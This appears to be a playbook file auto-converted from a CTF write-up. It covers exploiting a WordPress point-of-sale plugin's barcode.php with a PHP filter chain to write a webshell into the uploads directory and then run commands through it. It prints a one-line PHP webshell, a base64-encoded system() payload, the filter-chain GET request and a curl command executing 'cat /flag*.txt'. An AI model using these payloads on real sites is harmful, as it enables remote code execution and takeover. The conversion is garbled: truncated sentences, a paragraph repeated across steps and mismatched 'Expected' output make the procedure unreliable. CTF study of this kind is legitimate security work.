---
id: challenge-sneaky-0f468e
name: Sneaky
description: 5 solves / 964 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: misc
triggers: [sneaky, encoding, patchstack alliance ctf s 02 e 01]
tools: [curl, file, git, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-f627d33cb682
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Sneaky

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-f627d33cb682.json` (`TECH-E8D5C1F81BE41F0A`)
**Source validation:** `imported`

## When to use

- Sneaky
- encoding
- Patchstack Alliance CTF S 02 E 01

## Steps

### 1. Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the server-given/docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with 3 plugins, which are mwb-point-of-sale-pos-for-woocommerce, matomo, and koko-analytics. It also set the directory /var/www/html/wp-content/uploads/'s permission to be writable. After a quick look of plugin mwb-point-of-sale-pos-for-woocommerce's source code, we can see that i

```bash
<?=`$_GET[0]`;
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|19:13:03(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|19:13:05(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile inflating: server-given/.DS_Store [...] inflating: server-given/Dockerf

### 2. Exploitation

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil Documented artifact: php://filter/write=convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=/var/www/html/wp-content/uploads/webshell.php

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔] └> ./php_filter_chain_generator.py --chain 'AAAAAAA' [+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg) php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp ... [...] @chmod -R 755 /var/www/html/wp-content/uploads

### 3. Exploitation (command 2)

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil Documented artifact: GET /wp-content/plugins/mwb-point-of-sale-pos-for-woocommerce/package/lib/php-barcode-master/barcode.php?filepath=php://filter/write=convert.iconv.UTF8.CSISO2022KR|[...]|convert.base64-decode/resource=/var/www/html/wp-content/uploads/webshell.php HTTP/1.1 Host: {target_ip}:9108

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔] └> ./php_filter_chain_generator.py --chain 'AAAAAAA' [+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg) php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp ... [...] @chmod -R 755 /var/www/html/wp-content/uploads

### 4. Exploitation (command 3)

Armed with above information, we can use PHP filter chain generator developed by Synackti. We can use this tool to generate a PHP filter chain that converts some of the raw bytes data in the PNG image into our own PHP code: Note: Those A's in the front are padding characters. Otherwise, the < character will be converted into a different character. Also, since we want our injected PNG image file is writing to the file system, not into the temporary file (php://temp), we need to change the PHP fil

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sneaky)-[2025.02.26|20:27:18(HKT)]
└> curl -s --get http://{target_ip}:9108/wp-content/uploads/webshell.php --data-urlencode 'cmd=cat /flag*.txt'
<REDACTED_FLAG>
```

**Expected:** ┌[siunam♥Mercury]-(/opt/php_filter_chain_generator)-[2025.02.26|20:10:22(HKT)]-[git://main ✔] └> ./php_filter_chain_generator.py --chain 'AAAAAAA' [+] The following gadget chain will generate the following code : AAAAAAA (base64 value: QUFBQUFBQTw/cGhwIHN5c3RlbSgkX0dFVFsiY21kIl0pOyA/Pg) php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|[...]|convert.base64-decode/resource=php://temp ... [...] @chmod -R 755 /var/www/html/wp-content/uploads

## Placeholders to review

`S02E01`, `HKT`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
